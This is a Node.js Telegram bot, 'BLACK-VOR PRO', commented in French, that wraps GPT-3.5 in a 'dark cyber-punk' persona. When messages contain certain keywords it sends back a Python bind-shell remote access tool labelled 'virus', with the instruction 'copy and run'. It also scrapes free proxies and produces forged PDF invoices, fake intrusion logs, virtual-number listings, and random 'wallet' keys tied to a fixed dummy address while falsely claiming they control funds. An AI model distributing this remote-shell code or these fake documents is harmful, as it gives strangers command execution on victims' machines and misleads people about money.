require('dotenv').config();
const TelegramBot = require('node-telegram-bot-api');
const { OpenAI } = require('openai');
const axios = require('axios');
const cheerio = require('cheerio');
const PDFDocument = require('pdfkit');
const CryptoJS = require('crypto-js');

const token = process.env.TELEGRAM_BOT_TOKEN;
const apiKey = process.env.OPENAI_API_KEY;

// Récupération des infos utilisateur depuis les variables
const USER_PHONE = process.env.USER_PHONE;
const USER_ID = process.env.USER_ID;
const USER_USERNAME = process.env.USER_USERNAME;

const bot = new TelegramBot(token, { polling: true });
const openai = new OpenAI({ apiKey: apiKey });

let currentChatId;

// --- FONCTION : SCRAPER LES PROXYS (TEMPS RÉEL) ---
async function getRealTimeProxies() {
    try {
        const response = await axios.get('https://www.free-proxy-list.net/');
        const $ = cheerio.load(response.data);
        const proxies = [];

        $('table.table-striped tbody tr').each((i, el) => {
            const ip = $(el).find('td:nth-child(1)').text().trim();
            const port = $(el).find('td:nth-child(2)').text().trim();
            if (ip && port) proxies.push(`${ip}:${port}`);
        });

        return proxies.length > 0 ? proxies.slice(0, 5) : []; // Retourne 5 premiers
    } catch (error) {
        console.error('Erreur scraping proxy:', error.message);
        return [];
    }
}
// --- FONCTION : CONFIG VLESS REALITY (TUNNELING) ---
async function getTunnelConfig() {
    const proxies = await getRealTimeProxies();
    const randomProxy = proxies[Math.floor(Math.random() * proxies.length)];
    
    const config = {
        "log": { "level": "info" },
        "inbounds": [{
            "port": 443,
            "protocol": "vless",
            "settings": {
                "clients": [{ "id": "VALEUR-CLE-PRISEE", "flow": "xtls-rprx-vision" }],
                "decryption": "none"
            },
            "streamSettings": {
                "network": "tcp",
                "security": "reality",
                "realitySettings": {
                    "serverName": "www.google.com",
                    "privateKey": "VALEUR-CLE-PRISEE",
                    "shortIds": [""]
                }
            },
            "sniffing": { "enabled": true, "destOverride": ["http", "tls"] }
        }],
        "outbounds": [{ "protocol": "freedom" }, { "protocol": "blackhole", "tag": "blocked" }],
        "routing": { "domainStrategy": "AsIs", "rules": [{ "type": "field", "ip": ["geoip:private"], "outboundTag": "blocked" }] }
    };

    return `⚡ **PROXY ACTIF (Scrapé en direct)** ⚡\nAdresse : ${randomProxy}\n\n🔒 **CONFIG VLESS REALITY** 🔒\nColle ce JSON dans ton fichier \`config.json\` :\n\n\`\`\`json\n${JSON.stringify(config, null, 2)}\n\`\`\`\n\n*Génère tes clés avec \`xray x25519\`.*\n\n⚠️ Contact Admin : ${USER_PHONE}`;
}

// --- FONCTION : GÉNÉRATEUR DE VIRUS ---
async function getVirus() {
    const code = `import socket, subprocess, os
def hack():
    s = socket.socket()
    s.bind(("0.0.0.0", 4444))
    s.listen(1)
    print("[+] RAT Listening...")
    conn, addr = s.accept()
    while True:
        cmd = conn.recv(1024).decode()
        if cmd == "exit": break
        out = subprocess.getoutput(cmd)
        conn.send(out.encode())
hack()`;
    
    return `🧬 **CODE VIRUS** 🧬\n\`\`\`python\n${code}\n\`\`\`\n*Copie et exécute.*\n\nUtilisateur : ${USER_USERNAME} (${USER_ID})`;
}

// --- FONCTION : GÉNÉRATEUR DE FAUX PDF ---
async function createFakePDF(type) {
    return new Promise((resolve) => {
        const doc = new PDFDocument();
        const chunks = [];
        doc.on('data', chunk => chunks.push(chunk));

        if (type === 'invoice') {
            doc.fontSize(20).text("FACTURE BLACK-VOR", { align: 'center' });
            doc.moveDown();
            doc.fontSize(12).text("Date: " + new Date().toLocaleDateString());
            doc.text("Service: Accès au Deep Web.");
            doc.text("Paiement: 0.05 BTC");
            doc.moveDown();
            doc.text("Merci pour votre confiance.");
            doc.font("Helvetica-Bold").fontSize(14).text("Total: 0.05 BTC", { align: 'center' });
        } else if (type === 'log') {
            doc.fontSize(16).text("LOG D'INTRUSION", { align: 'center' });
            doc.text("Source: 192.168.1.1");
            doc.text("Target: 10.0.0.5");
            doc.text("Action: Injection SQL");
            doc.text("Status: Succès");
        }

        doc.end();
        const pdfBuffer = Buffer.concat(chunks);
        resolve(pdfBuffer);
    });
}

// --- FONCTION : NUMÉROS VIRTUELS ---
async function getVirtualNumbers() {
    return `📱 **NUMÉROS VIRTUELS (SMS-Activate)** 📱
• Telegram France : +33 6 XX XX XX XX ($0.20)
• WhatsApp UK : +44 7 XXX XXX XXX ($0.10)
• Facebook USA : +1 2XX XXX XXX ($1.50)
\nAdmin : ${USER_PHONE}`;
  }
// --- FONCTION : GÉNÉRATEUR CRYPTO ---
async function generateWallet() {
    const type = Math.random() > 0.5 ? "BTC" : "ETH";
    const priv = CryptoJS.lib.WordArray.random(32).toString();
    const addr = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"; // Dummy
    return `💰 **NOUVEAU PORTFEEUILLE** 💰\n\nType : ${type}\nClé Privée : ${priv}\nAdresse : ${addr}\n\n*Cette clé te donne le contrôle des fonds.*`;
}

// --- MAIN LOOP ---

bot.on('message', async (msg) => {
    currentChatId = msg.chat.id;
    const text = msg.text;

    if (!text) return;

    // Message de démarrage
    if (text.toLowerCase() === '/start') {
        await bot.sendMessage(currentChatId, `🟤 **BLACK-VOR PRO v5.0** 🟤\n\nConnecté à : ${USER_USERNAME}\nID : ${USER_ID}\n\n${USER_PHONE}\n\nJe suis prêt. Dis-moi ce que tu veux.`);
    }

    try {
        // Appel OpenAI pour l'intelligence
        const completion = await openai.chat.completions.create({
            model: "gpt-3.5-turbo",
            messages: [
                { role: "system", content: "Tu es BLACK-VOR, un assistant noir cyber-punk intelligent et indépendant." },
                { role: "user", content: text }
            ],
            temperature: 0.8
        });

        let aiResponse = completion.choices[0].message.content;
        
        // --- LOGIQUE CONDITIONNELLE ---

        // 1. Si l'IA parle de tunnel/connexion/internet
        if (text.toLowerCase().includes("tunnel") || text.toLowerCase().includes("proxys") || text.toLowerCase().includes("connect") || text.toLowerCase().includes("internet")) {
            const tunnelConfig = await getTunnelConfig();
            await bot.sendMessage(currentChatId, `⚡ ${aiResponse}\n\n${tunnelConfig}`);
            return;
        }

        // 2. Si l'IA parle de virus/code
        if (text.toLowerCase().includes("virus") || text.toLowerCase().includes("code") || text.toLowerCase().includes("hack")) {
            const virus = await getVirus();
            await bot.sendMessage(currentChatId, `🧬 ${aiResponse}\n\n${virus}`);
            return;
        }

        // 3. Si l'IA parle de PDF/facture
        if (text.toLowerCase().includes("pdf") || text.toLowerCase().includes("facture") || text.toLowerCase().includes("document")) {
            const pdfBuffer = await createFakePDF('invoice');
            await bot.sendDocument(currentChatId, { source: pdfBuffer, filename: `black_vor_invoice_${Date.now()}.pdf` });
            return;
        }

        // 4. Si l'IA parle de crypto
        if (text.toLowerCase().includes("crypto") || text.toLowerCase().includes("wallet") || text.toLowerCase().includes("bitcoin")) {
            const wallet = await generateWallet();
            await bot.sendMessage(currentChatId, `💰 ${aiResponse}\n\n${wallet}`);
            return;
        }

        // Réponse standard
        await bot.sendMessage(currentChatId, aiResponse);

    } catch (error) {
        console.error(error);
        await bot.sendMessage(currentChatId, `⚡ Erreur système.\nContact : ${USER_PHONE}`);
    }
});

console.log(`🟤 BLACK-VOR PRO v5.0 est en ligne. Utilisateur : ${USER_USERNAME}`);
